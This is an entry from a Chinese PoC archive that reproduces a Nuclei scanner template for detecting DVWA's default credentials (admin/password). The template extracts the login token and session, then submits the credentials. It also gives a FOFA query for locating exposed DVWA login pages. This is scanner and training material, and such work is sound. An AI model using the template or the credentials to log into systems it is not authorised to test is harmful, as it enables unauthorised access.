---
title: 'dvwa-default-login: DVWA Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: dvwa-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dvwa/dvwa-default-login.yaml
biupoc_url: https://poc.biu.life/ti/xtKEKstZYAlZ--7r_NhlJ5zccDslR4BJxFN5h-oxmla8rIIEZ4dI-3cKcf8hfSmSxFKGkeIeMA
references:
- https://github.com/digininja/DVWA
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dvwa/dvwa-default-login.yaml
- https://www.stationx.net/dvwa-damn-vulnerable-web-application/
- https://www.edgenexus.io/dvwa/
- https://hub.docker.com/r/vulnerables/web-dvwa
- https://s4e.io/tools/dvwa-default-login-scanner
- https://www.cybrary.it/blog/sql-injection-lab-part-2-dvwa-login-low-security-level-submit
---

# dvwa-default-login: DVWA Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xtKEKstZYAlZ--7r_NhlJ5zccDslR4BJxFN5h-oxmla8rIIEZ4dI-3cKcf8hfSmSxFKGkeIeMA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dvwa-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Damn Vulnerable Web App (DVWA) is a test application for security professionals. The hard coded credentials are part of a security testing scenario.fofa: app="Damn-Vulnerable-Web-App-(DVWA)-Login"

## PoC

```yaml
id: dvwa-default-login

info:
  name: DVWA Default Login
  author: pdteam
  severity: critical
  description: Damn Vulnerable Web App (DVWA) is a test application for security professionals. The hard coded credentials are part of a security testing scenario.
  reference:
    - https://opensourcelibs.com/lib/dvwa
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 2
  tags: dvwa,default-login,vuln

http:
  - raw:
      - |
        GET /login.php HTTP/1.1
        Host: {{Hostname}}
        Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
        Connection: close
      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: PHPSESSID={{session}}; security=low
        Connection: close

        username={{username}}&password={{password}}&Login=Login&user_token={{token}}

    payloads:
      username:
        - admin
      password:
        - password
    attack: pitchfork

    extractors:
      - type: regex
        name: token
        group: 1
        internal: true
        part: body
        regex:
          - "hidden' name='user_token' value='([0-9a-z]+)'"

      - type: kval
        name: session
        internal: true
        part: body
        kval:
          - PHPSESSID
    host-redirects: true
    matchers:
      - type: word
        words:
          - "You have logged in as 'admin'"
# digest: 490a004630440220201404365eba7e7c66a3871324f4c85765baa33dc5f62c39b438d8a8cc488a0d02200db97a8412317790ab5a3b918351a34709d536ace525794b06570ccccf9ccf9e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dvwa-default-login-dvwa-default-login.yaml`](../../pocs/2025/2025_dvwa-default-login-dvwa-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dvwa/dvwa-default-login.yaml
- https://github.com/digininja/DVWA
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dvwa/dvwa-default-login.yaml
- https://www.stationx.net/dvwa-damn-vulnerable-web-application/
- https://www.edgenexus.io/dvwa/
- https://hub.docker.com/r/vulnerables/web-dvwa
- https://s4e.io/tools/dvwa-default-login-scanner
- https://www.cybrary.it/blog/sql-injection-lab-part-2-dvwa-login-low-security-level-submit
